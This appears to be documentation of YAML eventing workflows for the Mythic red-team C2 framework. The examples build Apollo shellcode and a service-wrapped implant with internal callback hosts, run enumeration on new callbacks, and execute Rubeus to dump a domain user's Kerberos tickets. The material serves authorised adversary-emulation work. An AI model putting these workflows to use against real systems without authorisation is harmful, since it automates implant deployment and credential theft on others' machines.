# Mythic Eventing — Workflow Examples

All examples are YAML. Upload via **Eventing → New Event Groups**.

---

## Auto situational awareness on new callback

```yaml
name: "windows enum on callback"
description: "Run basic enum when a new Windows callback checks in"
trigger: callback_new
trigger_data:
  payload_types:
    - apollo
run_as: bot

steps:
  - name: "whoami"
    inputs:
      CB: env.display_id
    action: task_create
    action_data:
      callback_display_id: CB
      command_name: shell
      params: whoami

  - name: "hostname"
    depends_on:
      - "whoami"
    inputs:
      CB: env.display_id
    action: task_create
    action_data:
      callback_display_id: CB
      command_name: shell
      params: hostname
```

---

## Build payload chain (shellcode → service wrapper)

```yaml
name: "apollo service chain"
description: "Build apollo shellcode then wrap in service exe"
trigger: manual
run_as: self

steps:
  - name: "apollo bin"
    description: "generate shellcode"
    action: payload_create
    action_data:
      payload_type: apollo
      description: "apollo test payload shellcode"
      selected_os: Windows
      build_parameters:
        - name: output_type
          value: Shellcode
      filename: apollo.bin
      c2_profiles:
        - c2_profile: websocket
          c2_profile_parameters:
            AESPSK: aes256_hmac
            callback_host: "ws://192.168.0.118"
            tasking_type: Push
      commands:
        - shell
        - exit
        - load
    outputs:
      PayloadUUID: uuid

  - name: "apollo service"
    description: "service exe with apollo shellcode"
    depends_on:
      - "apollo bin"
    inputs:
      WRAPPER_UUID: "apollo bin.PayloadUUID"
    action: payload_create
    action_data:
      payload_type: service_wrapper
      description: "apollo service exe"
      selected_os: Windows
      build_parameters:
        - name: version
          value: "4.0"
        - name: arch
          value: x64
      filename: apollo_service.exe
      wrapped_payload: WRAPPER_UUID
    outputs:
      ServicePayloadUUID: uuid
```

---

## Task with uploaded file (workflow attachment)

Attach `Rubeus.exe` via the paperclip icon, then reference it:

```yaml
name: "execute uploaded assembly"
description: "Run a workflow-attached file on callback"
trigger: keyword
keywords:
  - run_rubeus
run_as: trigger

steps:
  - name: "run rubeus"
    inputs:
      CALLBACK_ID: env.display_id
      FILE_ID: workflow.Rubeus.exe
      APIToken: mythic.apitoken
    action: task_create
    action_data:
      callback_display_id: CALLBACK_ID
      command_name: execute_assembly
      params_dictionary:
        file: FILE_ID
        arguments: "dump /user:DOMAIN\\user"
      payload_type: apollo
```

---

## Custom function with GraphQL access

Requires event container `my_automation` with function `on_new_callback`:

```yaml
name: "custom callback handler"
description: "Run Python logic on new callbacks"
trigger: callback_new
run_as: bot

steps:
  - name: "custom logic"
    inputs:
      CALLBACK_UUID: env.uuid
      DISPLAY_ID: env.display_id
      APIToken: mythic.apitoken
    action: custom_function
    action_data:
      container_name: my_automation
      function_name: on_new_callback
    environment:
      notify_slack: "true"
```

---

## Conditional check — skip steps on failure

```yaml
name: "conditional payload build"
description: "Skip wrapper if opsec check fails"
trigger: manual
run_as: self

steps:
  - name: "build base"
    action: payload_create
    action_data:
      payload_type: apollo
      selected_os: Windows
      filename: base.bin
      c2_profiles:
        - c2_profile: http
          c2_profile_parameters:
            AESPSK: aes256_hmac
            callback_host: "https://10.0.0.5"
    outputs:
      PayloadUUID: uuid

  - name: "opsec check"
    depends_on:
      - "build base"
    action: conditional_check
    action_data:
      container_name: my_automation
      function_name: check_opsec
      steps:
        - "wrap payload"

  - name: "wrap payload"
    depends_on:
      - "opsec check"
    inputs:
      BASE_UUID: "build base.PayloadUUID"
    action: payload_create
    action_data:
      payload_type: service_wrapper
      wrapped_payload: BASE_UUID
      selected_os: Windows
      filename: wrapped.exe
```

---

## Task intercept (block dangerous commands)

```yaml
name: "block rm -rf"
description: "Intercept and block destructive shell commands"
trigger: task_intercept
run_as: lead

steps:
  - name: "intercept shell"
    action: task_intercept
    action_data:
      container_name: my_automation
```

Event container implements one `task_intercept` handler per container. Receives task id + GraphQL access.

---

## Response intercept (sanitize output)

```yaml
name: "redact secrets in output"
description: "Scrub sensitive strings before operator sees output"
trigger: response_intercept
run_as: lead

steps:
  - name: "scrub output"
    action: response_intercept
    action_data:
      container_name: my_automation
```

---

## Cron-scheduled workflow

```yaml
name: "weekly report"
description: "Run automation every Monday morning"
trigger: cron
trigger_data:
  cron: "0 9 * * 1"
run_as: bot
environment:
  report_type: weekly

steps:
  - name: "generate report"
    action: custom_function
    action_data:
      container_name: my_automation
      function_name: generate_report
```

---

## Keyword trigger with extra context

Use when another workflow or operator triggers via keyword:

```yaml
name: "keyword triggered enum"
description: "Run enum with passed-in callback id"
trigger: keyword
keywords:
  - run_enum
run_as: trigger

steps:
  - name: "enum"
    inputs:
      CALLBACK_ID: env.display_id
    action: task_create
    action_data:
      callback_display_id: CALLBACK_ID
      command_name: shell
      params: whoami /all
```

When triggering via keyword manually, pass `trigger_data` with fields your `env.*` inputs expect.

---

## Global environment

```yaml
name: "shared config workflow"
trigger: manual
run_as: self
environment:
  C2_HOST: "https://10.0.0.5"
  DEFAULT_SLEEP: "10"

steps:
  - name: "task with env"
    action: task_create
    action_data:
      callback_display_id: 1
      command_name: sleep
      params: "10"
    environment:
      step_note: "uses global DEFAULT_SLEEP if substituted via inputs"
```

Per-step `environment` merges with workflow-level `environment`.
